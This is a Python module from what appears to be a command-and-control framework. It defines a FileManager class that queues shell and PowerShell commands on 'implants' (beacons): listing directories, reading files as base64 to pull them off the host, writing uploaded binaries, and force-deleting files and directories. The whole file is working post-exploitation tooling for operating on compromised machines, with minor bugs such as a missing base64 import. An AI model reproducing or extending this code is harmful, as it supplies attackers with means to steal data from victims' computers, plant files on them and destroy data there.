"""
File Manager — File operations on implants
"""

import time
import os
from typing import Dict, List, Optional, Any

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class FileManager:
    """
    File operations module
    
    Methods:
    - List files
    - Read files
    - Write files
    - Delete files
    - Copy files
    - Move files
    - Create directories
    - Get file info
    """
    
    @staticmethod
    def list_directory(implant_id: str, path: str = ".") -> Optional[int]:
        """
        List directory contents
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"dir {path}")
    
    @staticmethod
    def list_directory_long(implant_id: str, path: str = ".") -> Optional[int]:
        """
        List directory with detailed information
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"dir {path} /a")
    
    @staticmethod
    def list_recursive(implant_id: str, path: str = ".") -> Optional[int]:
        """
        List directory recursively
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"dir {path} /s")
    
    @staticmethod
    def read_file(implant_id: str, file_path: str) -> Optional[int]:
        """
        Read a file
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"type {file_path}")
    
    @staticmethod
    def read_file_base64(implant_id: str, file_path: str) -> Optional[int]:
        """
        Read a file as base64 (for binary files)
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'{file_path}\'))"'
        )
    
    @staticmethod
    def write_file(implant_id: str, file_path: str, content: str) -> Optional[int]:
        """
        Write content to a file
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            content: File content
            
        Returns:
            Task ID or None
        """
        # Escape content for command line
        escaped = content.replace('"', '\\"')
        return manager.add_task(
            implant_id,
            f'echo "{escaped}" > {file_path}'
        )
    
    @staticmethod
    def write_file_base64(implant_id: str, file_path: str, base64_content: str) -> Optional[int]:
        """
        Write base64 content to a file (for binary files)
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            base64_content: Base64 encoded content
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'powershell -command "[IO.File]::WriteAllBytes(\'{file_path}\', [Convert]::FromBase64String(\'{base64_content}\'))"'
        )
    
    @staticmethod
    def delete_file(implant_id: str, file_path: str) -> Optional[int]:
        """
        Delete a file
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"del {file_path}")
    
    @staticmethod
    def delete_file_force(implant_id: str, file_path: str) -> Optional[int]:
        """
        Force delete a file
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"del {file_path} /f /q")
    
    @staticmethod
    def copy_file(implant_id: str, source: str, destination: str) -> Optional[int]:
        """
        Copy a file
        
        Args:
            implant_id: Beacon ID
            source: Source path
            destination: Destination path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"copy {source} {destination}")
    
    @staticmethod
    def move_file(implant_id: str, source: str, destination: str) -> Optional[int]:
        """
        Move a file
        
        Args:
            implant_id: Beacon ID
            source: Source path
            destination: Destination path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"move {source} {destination}")
    
    @staticmethod
    def create_directory(implant_id: str, path: str) -> Optional[int]:
        """
        Create a directory
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"mkdir {path}")
    
    @staticmethod
    def remove_directory(implant_id: str, path: str) -> Optional[int]:
        """
        Remove a directory
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"rmdir {path}")
    
    @staticmethod
    def remove_directory_force(implant_id: str, path: str) -> Optional[int]:
        """
        Force remove a directory
        
        Args:
            implant_id: Beacon ID
            path: Directory path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"rmdir {path} /s /q")
    
    @staticmethod
    def get_file_info(implant_id: str, file_path: str) -> Optional[int]:
        """
        Get file information
        
        Args:
            implant_id: Beacon ID
            file_path: File path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(implant_id, f"dir {file_path} /a")
    
    @staticmethod
    def download_file(implant_id: str, remote_path: str, local_path: str) -> Optional[int]:
        """
        Download file from implant (using task system)
        
        Args:
            implant_id: Beacon ID
            remote_path: Remote file path
            local_path: Local file path
            
        Returns:
            Task ID or None
        """
        # Read file as base64 and transfer
        return manager.add_task(
            implant_id,
            f'powershell -command "[Convert]::ToBase64String([IO.File]::ReadAllBytes(\'{remote_path}\'))"'
        )
    
    @staticmethod
    def upload_file(implant_id: str, local_path: str, remote_path: str) -> Optional[int]:
        """
        Upload file to implant
        
        Args:
            implant_id: Beacon ID
            local_path: Local file path
            remote_path: Remote file path
            
        Returns:
            Task ID or None
        """
        # Read local file
        try:
            with open(local_path, 'rb') as f:
                content = f.read()
            b64 = base64.b64encode(content).decode()
            return FileManager.write_file_base64(implant_id, remote_path, b64)
        except:
            return None
